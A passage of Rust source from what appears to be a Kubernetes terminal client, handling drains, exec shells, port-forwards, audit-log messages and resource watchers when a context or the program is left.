        return halt_drains(session, Some(id), Halt::Stop);
    }
    // A dialog opens only with an `Ops`, and both go with the context.
    let Some((ops, step)) = ops_for(app, step) else {
        return;
    };
    let (cluster, left) = (session.cluster(), session.left_dialog.clone());
    let before = turn_after(session, step);
    let (tx, asked) = (session.tx.clone(), (op.clone(), app.context_id()));
    let (halt, halted) = watch::channel(Halt::Go);
    let (shells, forwards) = (session.shells.clone(), session.forwards.clone());
    let (run, cut) = abortable(async move {
        if step == Step::Check {
            open_for_key(cluster.clone()).await;
        }
        let answer = match (&op, step) {
            (Op::Drain { node, uid }, Step::Send) => {
                run_drain(&ops, (node, uid), halted, (id, &tx)).await
            }
            // Of these only a refusal is an answer.
            (Op::Exec { .. }, Step::Send) => {
                connect_shell(&ops, &op, (id, &halted), (&shells, &tx)).await?
            }
            (Op::PortForward { .. }, Step::Send) => {
                begin_forward(&ops, &op, (id, &halted), (&forwards, &left, &tx)).await?
            }
            _ => run_step(&ops, &cluster.client, &op, step).await,
        };
        tell_op(&tx, id, answer, &op)
    });
    let (running, over) = oneshot::channel::<()>();
    let handle = session.runtime.spawn(async move {
        let _running = running;
        wait_for(before).await;
        run.await.ok().flatten()
    });
    session.op_tasks.borrow_mut().push(OpTask {
        id,
        step,
        asked,
        handle,
        over: Some(over),
        cut,
        halt: Some(halt),
        ends: false,
        answered: None,
    });
}

// The end of the write this step waits for, if one is still going on. A cancel cuts its check short.
fn turn_after(session: &Session, step: Step) -> Option<oneshot::Receiver<()>> {
    let mut tasks = session.op_tasks.borrow_mut();
    let before = tasks.last_mut().filter(|t| holds_up(session, t));
    let before = before.and_then(|t| t.over.take());
    let check = tasks.pop_if(|t| step == Step::Cancel && t.step == Step::Check);
    check.inspect(|check| check.cut.abort());
    before
}

// A drain waits for its last pod for up to two minutes after its context was left.
fn holds_up(session: &Session, task: &OpTask) -> bool {
    let stops = on_leave(&task.asked.0) == OnLeave::Stops;
    !(stops && task.step == Step::Send && is_left(session, task.id))
}

async fn wait_for(before: Option<oneshot::Receiver<()>>) {
    if let Some(before) = before {
        let _ = before.await;
    }
}

// What to say when k8rs is left before the answer was seen.
fn tell_op(tx: &mpsc::Sender<Msg>, id: u64, answer: OpAnswer, op: &Op) -> Option<String> {
    let text = unseen(&answer, op);
    // A closed channel means the UI has already exited.
    let _ = tx.send(Msg::Op(id, Box::new(answer)));
    text
}

type WaitingShells = Mutex<Vec<(u64, Shell)>>;

// Nothing when it connected: then the shell is in `shells`.
async fn connect_shell(
    ops: &Arc<Ops>,
    op: &Op,
    (id, halt): (u64, &watch::Receiver<Halt>),
    (shells, tx): (&WaitingShells, &mpsc::Sender<Msg>),
) -> Option<OpAnswer> {
    match ops.open_shell(op, halt).await {
        Ok(Ok(shell)) => {
            lock(shells).push((id, shell));
            let _ = tx.send(Msg::Shell);
            None
        }
        Ok(Err(outcome)) => Some(OpAnswer::Sent(Ok(outcome))),
        Err(err) => Some(OpAnswer::Sent(Err(bounded(&format!("{err:#}"))))),
    }
}

// Nothing when it is open: then the answer was sent, before anything of the forward itself. Nothing
// either when k8rs is left.
async fn begin_forward(
    ops: &Arc<Ops>,
    op: &Op,
    (id, halt): (u64, &watch::Receiver<Halt>),
    (tasks, left, tx): (&ForwardTasks, &AtomicU64, &mpsc::Sender<Msg>),
) -> Option<OpAnswer> {
    let forward = match ops.open_forward(op, halt).await {
        Ok(opened) => match opened? {
            Ok(forward) => forward,
            Err(outcome) => return Some(OpAnswer::Sent(Ok(outcome))),
        },
        Err(err) => return Some(OpAnswer::Sent(Err(bounded(&format!("{err:#}"))))),
    };
    if let Some(over) = serve_forward(forward, id, (tasks, left, tx)) {
        over.closed().await;
    }
    None
}

// For one whose context was left while it opened, what closes when it is over: the next step may
// ask for the same port.
fn serve_forward(
    forward: Forward,
    id: u64,
    (tasks, left, tx): (&ForwardTasks, &AtomicU64, &mpsc::Sender<Msg>),
) -> Option<watch::Sender<Option<ForwardEnd>>> {
    let context = forward.context().clone();
    // Held until the forward is in the list, so leaving the context or k8rs meanwhile misses none.
    let mut tasks = lock(tasks);
    let opened = OpAnswer::Sent(Ok(ops::Outcome::done()));
    // A closed channel means the UI has already exited.
    let _ = tx.send(Msg::Op(id, Box::new(opened)));
    let was_left = id <= left.load(Ordering::SeqCst);
    let (stop, stopped) = watch::channel(was_left.then_some(ForwardEnd::ContextLeft));
    let over = was_left.then(|| stop.clone());
    let tx = tx.clone();
    let handle = tokio::spawn(async move {
        let tell = |why| {
            let _ = tx.send(Msg::ForwardFailed(id, why));
        };
        let (mark, text) = forward.run(stopped, tell).await;
        let _ = tx.send(Msg::ForwardOver(id, mark, text.clone()));
        (mark == Mark::Warn).then_some(text)
    });
    tasks.push(ForwardTask {
        id,
        context,
        stop,
        handle,
    });
    over
}

// The first end counts. Without an id all of them.
fn end_forwards(session: &Session, id: Option<u64>, end: ForwardEnd) {
    let tasks = lock(&session.forwards);
    for task in tasks.iter().filter(|t| id.is_none_or(|id| t.id == id)) {
        task.stop.send_if_modified(|stop| {
            let first = stop.is_none();
            stop.get_or_insert(end);
            first
        });
    }
}

// Their ports are closed at once; only the audit lines are waited for.
fn finish_forwards(session: &Session, limit: Duration) -> Option<String> {
    end_forwards(session, None, ForwardEnd::Quit);
    let tasks = std::mem::take(&mut *lock(&session.forwards));
    let mut told = Vec::new();
    session.runtime.block_on(async {
        let end = tokio::time::Instant::now() + limit;
        for task in tasks {
            let place = place_of(session, task.id, &task.context);
            match tokio::time::timeout_at(end, task.handle).await {
                Ok(done) => told.extend(done.ok().flatten().map(|text| placed(&place, &text))),
                // It names no object.
                Err(_) => told.push(NO_FORWARD_LINE.to_owned()),
            }
        }
    });
    (!told.is_empty()).then(|| told.join("\n"))
}

fn on_forward(app: &mut App, session: &Session, msg: Msg) {
    match msg {
        Msg::ForwardOver(id, mark, text) => {
            lock(&session.forwards).retain(|t| t.id != id);
            forward_over(app, id, mark, &text);
        }
        Msg::ForwardFailed(id, why) => forward_failed(app, id, &why),
        _ => {}
    }
}

fn lock<T>(slot: &Mutex<T>) -> MutexGuard<'_, T> {
    slot.lock().unwrap_or_else(PoisonError::into_inner)
}

#[derive(Debug, PartialEq)]
enum OnLeave {
    // Its answer is said, see `say_late`.
    GoesOn,
    // Before its next call, see `halt_drains`; how far it came is said.
    Stops,
    // Also one that connects only afterwards, see `end_forwards`, `serve_forward` and
    // `end_left_shells`. That it had opened is not said.
    Ends,
}

// What leaving its context does to a write that was sent. Every write is named, so a new one does
// not compile before this is decided for it.
fn on_leave(op: &Op) -> OnLeave {
    match op {
        Op::RolloutRestart { .. }
        | Op::RolloutUndo { .. }
        | Op::Scale { .. }
        | Op::Replace { .. }
        | Op::DeletePod { .. }
        | Op::Cordon { .. }
        | Op::Suspend { .. }
        | Op::RunNow { .. }
        | Op::ApproveCsr { .. } => OnLeave::GoesOn,
        Op::Drain { .. } | Op::Evict { .. } => OnLeave::Stops,
        Op::Exec { .. } | Op::PortForward { .. } => OnLeave::Ends,
    }
}

// By `Esc` one drain, by leaving its context or k8rs all of them; no other eviction is sent.
fn halt_drains(session: &Session, id: Option<u64>, halt: Halt) {
    let tasks = session.op_tasks.borrow();
    // Leaving k8rs is told to every write: a shell or a forward that still opens gives up.
    let heeds = |t: &OpTask| halt != Halt::Left || on_leave(&t.asked.0) == OnLeave::Stops;
    let meant = tasks
        .iter()
        .filter(|t| id.is_none_or(|id| t.id == id) && heeds(t));
    for sender in meant.filter_map(|t| t.halt.as_ref()) {
        // A stop by the user stays theirs; leaving k8rs is by the user too, so it replaces both.
        sender.send_if_modified(|now| {
            let changes = halt != Halt::Left || *now == Halt::Go;
            if changes {
                *now = halt;
            }
            changes
        });
    }
}

async fn run_drain(
    ops: &Ops,
    node: (&str, &str),
    halt: watch::Receiver<Halt>,
    (id, tx): (u64, &mpsc::Sender<Msg>),
) -> OpAnswer {
    let tell = |at| {
        // A closed channel means the UI has already exited.
        let _ = tx.send(Msg::Op(id, Box::new(OpAnswer::Draining(at))));
    };
    match evict::drain(ops, node, halt, evict::PACE, tell).await {
        Ok(Ok(drained)) => OpAnswer::Drained(drained),
        Ok(Err((refused, None))) => OpAnswer::Sent(Ok(refused)),
        Ok(Err((refused, Some(plan)))) => OpAnswer::NotDrained(plan, refused),
        Err(err) => OpAnswer::Sent(Err(bounded(&format!("{err:#}")))),
    }
}

async fn run_step(ops: &Ops, client: &Client, op: &Op, step: Step) -> OpAnswer {
    let why = |err: anyhow::Error| bounded(&format!("{err:#}"));
    match step {
        Step::Check => {
            let list = async |target| match target {
                Some(target) => owned_replica_sets(client, target).await,
                None => Ok(HashMap::new()),
            };
            // Only the progress after the write needs them.
            let followed = op.workload().filter(|_| goal_of(op).is_some());
            let (checked, mut replica_sets) = tokio::join!(ops.check(op), list(followed));
            // Of a pod the workload is known only after the check.
            if let Ok(Checked {
                owner: Some(Owner::Workload(target)),
                ..
            }) = &checked
            {
                replica_sets = list(Some(target)).await;
            }
            let with = |checked| Checked {
                replica_sets,
                ..checked
            };
            OpAnswer::Checked(checked.map(with).map_err(why))
        }
        Step::Send => OpAnswer::Sent(ops.apply(op).await.map_err(why)),
        // A stop has no step of its own, see `halt_drains`.
        Step::Stop | Step::Cancel => OpAnswer::Cancelled(ops.cancel(op).map_err(why)),
        Step::Refuse => OpAnswer::Refused(ops.refuse(op).map_err(why)),
    }
}

fn refused_text(logged: &Result<(), String>, op: &Op) -> String {
    let why = writes_off(logged.clone()).replace('\n', " ");
    format!("the {} of {}: {why}", op.what(), op.object().label())
}

// Nothing else names the Job by now; what follows the first line is that the audit line is missing.
fn late_message(outcome: &ops::Outcome, op: &Op) -> String {
    let message = &outcome.message;
    match op.created_job().filter(|_| outcome.ok) {
        Some(created) => {
            let more = message.find('\n').map_or("", |at| &message[at..]);
            created + more
        }
        None => message.clone(),
    }
}

// Of a cancel only the reason: `finish_op` counts them.
fn unseen(answer: &OpAnswer, op: &Op) -> Option<String> {
    let name = op.object().label();
    match answer {
        OpAnswer::Checked(_)
        | OpAnswer::Cancelled(Ok(()))
        | OpAnswer::Refused(Ok(()))
        | OpAnswer::Draining(_) => None,
        OpAnswer::Refused(logged) => Some(refused_text(logged, op)),
        OpAnswer::Drained(drained) => {
            let lost = drained.unlogged.iter().map(|line| format!(" {line}"));
            let lost: String = lost.collect();
            Some(format!("the drain of {name}: {}{lost}", drained.summary()))
        }
        OpAnswer::Cancelled(Err(why)) => Some(why.clone()),
        OpAnswer::Sent(Ok(outcome)) | OpAnswer::NotDrained(_, outcome) => {
            let message = late_message(outcome, op).replace('\n', " ");
            Some(format!("the {} of {name}: {message}", op.what()))
        }
        OpAnswer::Sent(Err(why)) => Some(format!(
            "the {} of {name} was not sent: the audit log cannot be written: {why}",
            op.what()
        )),
    }
}

fn on_op(app: &mut App, session: &Session, id: u64, answer: OpAnswer) {
    // Not over yet, so leaving still waits for it.
    let over = !matches!(answer, OpAnswer::Draining(_));
    let step = match &answer {
        OpAnswer::Checked(_) => Step::Check,
        OpAnswer::Sent(_)
        | OpAnswer::NotDrained(..)
        | OpAnswer::Draining(_)
        | OpAnswer::Drained(_) => Step::Send,
        OpAnswer::Cancelled(_) => Step::Cancel,
        OpAnswer::Refused(_) => Step::Refuse,
    };
    let mut tasks = session.op_tasks.borrow_mut();
    for task in tasks.iter_mut().filter(|t| (t.id, t.step) == (id, step)) {
        if over {
            task.answered = Some(late_answer(&answer, &task.asked.0));
        }
        if is_left(session, id) {
            say_late(app, task);
        }
    }
    if !is_left(session, id) {
        apply_op(app, id, answer);
    }
}

// What the dialog would have said of a write. The reset of a context switch takes the dialog away,
// and a line that was not drawn yet.
fn late_answer(answer: &OpAnswer, op: &Op) -> Late {
    let mark = match answer {
        // An opened forward is closed without a word.
        OpAnswer::Sent(Ok(outcome)) if outcome.ok && on_leave(op) == OnLeave::Ends => {
            return None;
        }
        OpAnswer::Refused(logged) => {
            return Some((Mark::Error, refused_text(logged, op)));
        }
        OpAnswer::Sent(Ok(outcome)) if outcome.ok => {
            let is_logged = !outcome.message.contains('\n');
            if is_logged { Mark::Ok } else { Mark::Warn }
        }
        OpAnswer::Drained(drained) => match drained.headline().0 {
            Mark::Ok if drained.unlogged.is_some() => Mark::Warn,
            mark => mark,
        },
        OpAnswer::Cancelled(logged) => {
            let why = logged.clone().err()?;
            return Some((Mark::Warn, lost_cancels(Some(why), 1)));
        }
        _ => Mark::Error,
    };
    unseen(answer, op).map(|text| (mark, text))
}

// It names the context, because another cluster may be open by now, and long names differ at the
// end.
fn say_late(app: &mut App, task: &OpTask) {
    if let Some(Some((mark, text))) = &task.answered {
        let context = ui::fit_place(&task.asked.1, LATE_CONTEXT_MAX);
        say(app, *mark, &format!("In {context}: {text}"));
    }
}

// What goes before a line about a write on leaving k8rs: nothing when its context is still open.
// The name is whole, because two clusters may differ only at its start.
fn place_of(session: &Session, id: u64, context: &ContextId) -> String {
    if is_left(session, id) {
        format!("In {}: ", place_name(context))
    } else {
        String::new()
    }
}

fn placed(place: &str, text: &str) -> String {
    let lines: Vec<_> = text.lines().map(|line| format!("{place}{line}")).collect();
    lines.join("\n")
}

fn is_left_run(session: &Session, task: &OpTask) -> bool {
    let is_run = task.step == Step::Send && task.asked.0.created_job().is_some();
    is_run && is_left(session, task.id)
}

// Ends off the event loop, because the pod and the audit log may be slow; `ShellOver` brings the end.
fn begin_end(
    session: &Session,
    (id, op): (u64, Op),
    end: impl Future<Output = Over> + Send + 'static,
) {
    let tx = session.tx.clone();
    let running = session.runtime.spawn(end);
    let handle = session.runtime.spawn(async move {
        let ended = running.await;
        let told = shell_line(&op, ended.as_ref().ok());
        // Also after a panic, or `in_shell` would wait for nothing.
        let (mark, text) = match ended {
            Ok(over) => (over.mark, over.text),
            // The panic itself is said on leaving, by `add_panic_hook`.
            Err(_) => shell::crashed(&op),
        };
        let _ = tx.send(Msg::ShellOver(id, mark, text, told.is_some()));
        told
    });
    // Leaving waits for it in place of the task that connected.
    for task in session.op_tasks.borrow_mut().iter_mut() {
        if (task.id, task.step) == (id, Step::Send) {
            task.handle = handle;
            task.ends = true;
            break;
        }
    }
}

// What to say on leaving about the end of a shell: where it may be left, and that its line is
// missing. Without an `Over` neither is known, so both are said.
fn shell_line(op: &Op, over: Option<&Over>) -> Option<String> {
    let Some(over) = over else {
        return Some(format!("{}\n{NO_SHELL_LINE}", shell::left_in(op)));
    };
    let lost = over.lost.as_ref();
    let lost = lost.map(|why| format!("the audit log has no line for the end of a shell: {why}"));
    let told: Vec<_> = over.left.iter().cloned().chain(lost).collect();
    (!told.is_empty()).then(|| told.join("\n"))
}

// What is said on leaving stays until then: one row of the status may cut it off.
fn on_shell_over(
    app: &mut App,
    session: &Session,
    id: u64,
    (mark, text): (Mark, &str),
    lost: bool,
) {
    let mut tasks = session.op_tasks.borrow_mut();
    tasks.retain(|t| lost || (t.id, t.step) != (id, Step::Send));
    shell_over(app, id, mark, text);
}

// After every draw: what the screen has said is not said again on leaving.
// Except of a manual run that was left: one row cuts off the end, and nothing else names its Job.
fn forget_shown_op(session: &Session) {
    let mut tasks = session.op_tasks.borrow_mut();
    for task in tasks.iter_mut().filter(|t| is_left_run(session, t)) {
        task.answered.take_if(|late| late.is_some());
    }
    tasks.retain(|t| t.answered.is_none());
}

fn start_ops(app: &mut App, session: &Session) {
    for request in std::mem::take(&mut app.op_requests) {
        begin_op(app, session, request);
    }
}

// However the event loop ended.
fn leave_ops(app: &mut App, session: &Session, limit: Duration) -> Option<String> {
    cancel_confirm(app);
    // The text of an edit goes before anything waits: Ctrl+C kills k8rs from here on.
    app.confirm.as_mut().and_then(|c| c.edit.take());
    session.draft.take();
    halt_drains(session, None, Halt::Quit);
    start_ops(app, session);
    let mut told = Vec::from_iter(finish_op(session, limit));
    told.extend(finish_shells(session, limit));
    told.extend(finish_forwards(session, limit));
    (!told.is_empty()).then(|| told.join("\n"))
}

// They connected, but the event loop was over before they got the terminal. `end_session` looks again,
// for one that connected since.
fn finish_shells(session: &Session, limit: Duration) -> Vec<String> {
    let shells = std::mem::take(&mut *lock(&session.shells));
    // On tasks of their own: a disk that hangs would hold up the timeout too.
    let give_up = |(id, shell): (u64, Shell)| {
        let place = place_of(session, id, shell.context());
        let op = shell.op.clone();
        let end = async { shell.give_up(&End::NotOpened).await };
        (place, op, session.runtime.spawn(end))
    };
    let ends: Vec<_> = shells.into_iter().map(give_up).collect();
    let mut told = Vec::new();
    session.runtime.block_on(async {
        let by = tokio::time::Instant::now() + limit;
        for (place, op, end) in ends {
            let over = tokio::time::timeout_at(by, end).await;
            let line = shell_line(&op, over.ok().and_then(Result::ok).as_ref());
            told.extend(line.map(|line| placed(&place, &line)));
        }
    });
    told
}

// Leaving must neither lose the line of a cancel nor hang on a server that does not answer.
fn finish_op(session: &Session, limit: Duration) -> Option<String> {
    let tasks = session.op_tasks.take();
    let mut told = Vec::new();
    let mut lost: Vec<(LostCancel, usize)> = Vec::new();
    session.runtime.block_on(async {
        let end = tokio::time::Instant::now() + limit;
        for mut task in tasks {
            let place = place_of(session, task.id, &task.asked.1);
            let done = tokio::time::timeout_at(end, &mut task.handle).await;
            let text = done.map(|done| done.ok().flatten());
            match (task.step, text) {
                (Step::Cancel, Ok(None)) | (Step::Check | Step::Stop, Err(_)) => {}
                (Step::Refuse, Err(_)) => {
                    let op = &task.asked.0;
                    told.push(format!(
                        "{place}the audit log may have no line for the refused {} of {}",
                        op.what(),
                        op.object().label()
                    ));
                }
                (Step::Cancel, why) => count(&mut lost, (place, why.ok().flatten())),
                (_, Ok(text)) => told.extend(text.map(|text| placed(&place, &text))),
                (_, Err(_)) if task.ends => {
                    let line = shell_line(&task.asked.0, None);
                    told.extend(line.map(|line| placed(&place, &line)));
                }
                (Step::Send, Err(_)) => {
                    let op = &task.asked.0;
                    let says = no_answer_yet(op);
                    let says = if matches!(op, Op::Exec { .. }) {
                        Some(says)
                    } else {
                        told.push(placed(&place, &says));
                        None
                    };
                    let handle = task.handle;
                    session.unanswered.borrow_mut().push(Unanswered {
                        handle,
                        place,
                        says,
                    });
                }
            }
        }
    });
    let cancels = |((place, why), n): (LostCancel, usize)| placed(&place, &lost_cancels(why, n));
    told.extend(lost.into_iter().map(cancels));
    (!told.is_empty()).then(|| told.join("\n"))
}

// Without its connection k8rs cannot end a shell that opens after all.
fn no_answer_yet(op: &Op) -> String {
    let then = match op {
        Op::Exec { container, .. } => format!(
            "A sh may be left in the container {}: it runs no command and ends with the container",
            bounded(container)
        ),
        _ => op
            .maybe_created_job()
            .unwrap_or_else(|| "It may have been done; check it before you try again".into()),
    };
    let name = op.object().label();
    format!("no answer yet about the {} of {name}. {then}", op.what())
}

// Its place and why the audit log has no line for it; of one that is not over yet that is not known.
type LostCancel = (String, Option<String>);

fn count(lost: &mut Vec<(LostCancel, usize)>, cancel: LostCancel) {
    match lost.iter_mut().find(|(known, _)| *known == cancel) {
        Some((_, n)) => *n += 1,
        None => lost.push((cancel, 1)),
    }
}

fn lost_cancels(why: Option<String>, n: usize) -> String {
    let cancels = match n {
        1 => "the cancel".into(),
        n => format!("{n} cancels"),
    };
    match why {
        Some(why) => format!("the audit log has no line for {cancels}: {why}"),
        None => format!("the audit log may have no line for {cancels}"),
    }
}
// --- END FEATURE: write-task ---

fn stop_yaml(session: &Session) {
    if let Some((_, handle)) = session.yaml_task.borrow_mut().take() {
        handle.abort();
    }
}

fn sync_yaml(app: &App, session: &Session) {
    let wanted = app.yaml.as_ref().map(|v| v.id);
    sync_task(&session.yaml_task, wanted, |t| t.0, || stop_yaml(session));
}

// Where the rows of a Resources kind go, and the wish for a new LIST.
type RowsOut = (
    async_mpsc::Sender<KindUpdate<TableRow>>,
    watch::Receiver<()>,
);

fn watch_rows<R: KindRow + 'static>(api: Api<R::Obj>, (tx, again): RowsOut) -> JoinHandle<()> {
    let config = watcher::Config::default().page_size(ROW_PAGE);
    watch_with_relist(api, config, row_of::<R>, tx, again)
}

fn watch_gateway_rows(
    client: &kube::Client,
    kind: GatewayKind,
    namespace: Option<&str>,
    (tx, again): RowsOut,
) -> JoinHandle<()> {
    let api = gateway_api(client, kind, namespace);
    let row = move |obj: &DynamicObject| gateway_row(kind, obj);
    let config = watcher::Config::default().page_size(ROW_PAGE);
    watch_with_relist(api, config, row, tx, again)
}

fn watch_config_maps(api: Api<ConfigMap>, (tx, again): RowsOut) -> JoinHandle<()> {
    let config = watcher::Config::default().page_size(CONFIG_MAP_PAGE);
    watch_with_relist(api, config, row_of::<ConfigMapRow>, tx, again)
}

// Its page is the default 500: events can be many, and that keeps the round trips to a far cluster
// few, at the price of a higher peak when events carry huge annotations (docs/todo.md).
fn watch_event_rows(api: Api<CoreEvent>, (tx, again): RowsOut) -> JoinHandle<()> {
    let config = watcher::Config::default();
    watch_with_relist(api, config, row_of::<EventListRow>, tx, again)
}

// The one watch of the Resources tab's kind; a new kind or namespace replaces it.
fn begin_kind(session: &Session, request: KindRequest) {
    stop_kind(session);
    let KindRequest {
        id,
        kind,
        namespace,
    } = request;
    let runtime = &session.runtime;
    let _guard = runtime.enter();
    let client = session.cluster().watch_client.clone();
    let (tx, rx) = async_mpsc::channel(WATCH_BUFFER);
    let out = (tx, session.relist.subscribe());
    let ns = namespace.as_deref();
    let handle = match kind {
        KindId::Deployment => watch_rows::<DeploymentRow>(scoped_api(&client, ns), out),
        KindId::StatefulSet => watch_rows::<StatefulSetRow>(scoped_api(&client, ns), out),
        KindId::DaemonSet => watch_rows::<DaemonSetRow>(scoped_api(&client, ns), out),
        KindId::Job => watch_rows::<JobRow>(scoped_api(&client, ns), out),
        KindId::CronJob => watch_rows::<CronJobRow>(scoped_api(&client, ns), out),
        KindId::Hpa => watch_rows::<HpaRow>(scoped_api(&client, ns), out),
        KindId::Service => watch_rows::<ServiceRow>(scoped_api(&client, ns), out),
        KindId::Ingress => watch_rows::<IngressRow>(scoped_api(&client, ns), out),
        KindId::IngressClass => watch_rows::<IngressClassRow>(Api::all(client), out),
        KindId::NetworkPolicy => watch_rows::<NetworkPolicyRow>(scoped_api(&client, ns), out),
        KindId::GatewayClass => watch_gateway_rows(&client, GatewayKind::Class, ns, out),
        KindId::Gateway => watch_gateway_rows(&client, GatewayKind::Gateway, ns, out),
        KindId::HttpRoute => watch_gateway_rows(&client, GatewayKind::Route, ns, out),
        KindId::Pvc => watch_rows::<PvcRow>(scoped_api(&client, ns), out),
        KindId::Pv => watch_rows::<PvRow>(Api::all(client), out),
        KindId::StorageClass => watch_rows::<StorageClassRow>(Api::all(client), out),
        KindId::ConfigMap => watch_config_maps(scoped_api(&client, ns), out),
        KindId::ServiceAccount => watch_rows::<ServiceAccountRow>(scoped_api(&client, ns), out),
        KindId::Role => watch_rows::<RoleRow>(scoped_api(&client, ns), out),
        KindId::RoleBinding => watch_rows::<RoleBindingRow>(scoped_api(&client, ns), out),
        KindId::ClusterRole => watch_rows::<ClusterRoleRow>(Api::all(client), out),
        KindId::ClusterRoleBinding => watch_rows::<ClusterRoleBindingRow>(Api::all(client), out),
        // ponytail: the first LIST holds every event as a row before `trim_event_rows` keeps EVENTS_MAX (10000 events: 37 MB); cap it in the watch if a cluster has far more.
        KindId::Event => watch_event_rows(scoped_api(&client, ns), out),
    };
    let in_vain = session.kind_in_vain.clone();
    forward_counted(session, rx, in_vain, move |u| Msg::Kind(id, Box::new(u)));
    *session.kind_task.borrow_mut() = Some((id, handle));
}

// The one object whose restart or scale is followed, until that is over.
fn sync_follow(app: &App, session: &Session) {
    let wanted = app.follow.as_ref().filter(|f| !f.over);
    let running = session.follow_task.borrow().as_ref().map(|t| t.0);
    if running == wanted.map(|f| f.id) {
        return;
    }
    stop_follow(session);
    let Some(Follow { id, target, .. }) = wanted else {
        return;
    };
    let (id, kind) = (*id, target.kind);
    let _guard = session.runtime.enter();
    let api = ops::api(&session.cluster().watch_client, &target.object());
    let config = watcher::Config::default().fields(&format!("metadata.name={}", target.name));
    let (tx, rx) = async_mpsc::channel(WATCH_BUFFER);
    let handle = watch_kind(api, config, move |o| rollout(kind, o), tx);
    forward(session, rx, move |u| Msg::Follow(id, Box::new(u)));
    *session.follow_task.borrow_mut() = Some((id, handle));
}

fn stop_follow(session: &Session) {
    if let Some((_, handle)) = session.follow_task.borrow_mut().take() {
        handle.abort();
    }
}

fn stop_kind(session: &Session) {
    if let Some((_, handle)) = session.kind_task.borrow_mut().take() {
        handle.abort();
    }
}

fn sync_kind(app: &App, session: &Session) {
    let wanted = (app.tab == app::Tab::Resources).then_some(app.resources.id);
    sync_task(&session.kind_task, wanted, |t| t.0, || stop_kind(session));
}

// The six lists of the Analysis tab, one watch each, so a denied one leaves the others.
fn begin_reports(session: &Session, request: ReportRequest) {
    stop_reports(session);
    let ReportRequest { id, namespace } = request;
    let _guard = session.runtime.enter();
    let client = session.cluster().watch_client.clone();
    let ns = namespace.as_deref();
    let pdbs = scoped_api(&client, ns);
    let services = scoped_api(&client, ns);
    let pvcs = scoped_api(&client, ns);
    let ingresses = scoped_api(&client, ns);
    let certificates = certificate_api(&client, ns);
    let handles = [
        watch_report(session, id, pdbs, slim_pdb, ReportUpdate::Pdbs),
        watch_report(session, id, services, slim_service, ReportUpdate::Services),
        watch_report(session, id, pvcs, slim_pvc, ReportUpdate::Pvcs),
        watch_report(
            session,
            id,
            ingresses,
            slim_ingress,
            ReportUpdate::Ingresses,
        ),
        watch_report(session, id, Api::all(client), slim_csr, ReportUpdate::Csrs),
        watch_report(
            session,
            id,
            certificates,
            slim_certificate,
            ReportUpdate::Certificates,
        ),
    ];
    *session.report_task.borrow_mut() = Some((id, handles));
}

// Call it inside the runtime.
fn watch_report<K>(
    session: &Session,
    id: u64,
    api: Api<K>,
    slim: fn(&K) -> K,
    wrap: fn(Box<KindUpdate<K>>) -> ReportUpdate,
) -> JoinHandle<()>
where
    K: kube::Resource + Clone + DeserializeOwned + Debug + Send + 'static,
{
    let (tx, rx) = async_mpsc::channel(WATCH_BUFFER);
    forward(session, rx, move |u| Msg::Report(id, wrap(Box::new(u))));
    let config = watcher::Config::default().page_size(ROW_PAGE);
    watch_with_relist(api, config, slim, tx, session.relist.subscribe())
}

fn stop_reports(session: &Session) {
    if let Some((_, handles)) = session.report_task.borrow_mut().take() {
        handles.iter().for_each(JoinHandle::abort);
    }
}

fn sync_reports(app: &App, session: &Session) {
    let wanted = (app.tab == app::Tab::Analysis).then_some(app.reports.id);
    sync_task(
        &session.report_task,
        wanted,
        |t| t.0,
        || stop_reports(session),
    );
}

fn stop_describe(session: &Session) {
    if let Some(task) = session.describe_task.borrow_mut().take() {
        task.handles.iter().for_each(JoinHandle::abort);
    }
}

fn sync_describe(app: &App, session: &Session) {
    let wanted = app.describe.as_ref().map(|v| v.id);
    sync_task(
        &session.describe_task,
        wanted,
        |t| t.id,
        || stop_describe(session),
    );
}

// A plain thread: one sleep per failure, never a poll loop.
fn retry_later(tx: mpsc::Sender<Msg>, msg: Msg) {
    thread::spawn(move || {
        thread::sleep(RETRY_EVERY);
        let _ = tx.send(msg);
    });
}

fn on_loaded(app: &mut App, session: &Session, result: Result<Loaded, Failure>) {
    match result {
        Ok(loaded) => {
            let namespace = loaded.fallback.as_ref().map(|f| f.namespace.clone());
            apply_loaded(app, loaded);
            start_watchers(session, namespace.as_deref());
            resume_view(app);
        }
        Err(failure) => {
            let failure = failure.of_login(session.cluster().login.is_some());
            use k8s::ApiFailure::{LoginExpired, LoginRefused};
            // Only `r` connects anew: the timer must not run a program the kubeconfig names by then.
            let is_refused = matches!(failure.kind, LoginExpired | LoginRefused);
            let cluster = session.cluster();
            cluster.refused.fetch_or(is_refused, Ordering::Relaxed);
            if failure.kind == LoginRefused {
                // Of a tab that was opened while this load ran; `resume_view` asks again.
                stop_kind(session);
                stop_reports(session);
                stop_version(session);
            }
            if apply_load_failure(app, failure) {
                retry_later(session.tx.clone(), Msg::Retry(session.epoch.get()));
            }
        }
    }
}

// The watcher's LIST arrives first as `Listed`, then every change; each update is forwarded
// into the one channel the event loop blocks on. All but the nodes follow the load's fallback namespace.
fn start_watchers(session: &Session, pod_namespace: Option<&str>) {
    stop_watchers(session);
    let _guard = session.runtime.enter();
    let client = session.cluster().watch_client.clone();
    // Only Jobs and HPAs take small pages: smaller pod pages delay the live rows and save little,
    // since `load` lists the same pods in pages of 500 and sets the peak (docs/todo.md).
    let all = watcher::Config::default();
    let small = all.clone().page_size(ROW_PAGE);
    let warnings = all.clone().fields(POD_EVENTS);
    let refused = all.clone().fields(CREATE_EVENTS);
    let nodes = Api::<Node>::all(client.clone());
    let pods = scoped_api::<Pod>(&client, pod_namespace);
    let events = scoped_api::<CoreEvent>(&client, pod_namespace);
    let jobs = scoped_api::<Job>(&client, pod_namespace);
    let hpas = scoped_api::<HorizontalPodAutoscaler>(&client, pod_namespace);
    *session.watch_tasks.borrow_mut() = vec![
        watch_store(session, nodes, all.clone(), slim_node, Msg::Nodes),
        watch_store(session, pods, all, slim, Msg::Pods),
        watch_store(session, events.clone(), warnings, slim_event, Msg::Events),
        watch_store(session, events, refused, slim_create_event, Msg::Creates),
        watch_store(session, jobs, small.clone(), slim_job, Msg::Jobs),
        watch_store(session, hpas, small, slim_hpa, Msg::Hpas),
    ];
}

// One store's watch, forwarded under the current epoch. Call it inside the runtime.
fn watch_store<K, R>(
    session: &Session,
    api: Api<K>,
    config: watcher::Config,
    to_row: fn(&K) -> R,
    msg: fn(u64, Box<KindUpdate<R>>) -> Msg,
) -> JoinHandle<()>
where
    K: kube::Resource + Clone + DeserializeOwned + Debug + Send + 'static,
    R: Send + 'static,
{
    let epoch = session.epoch.get();
    let (tx, rx) = async_mpsc::channel(WATCH_BUFFER);
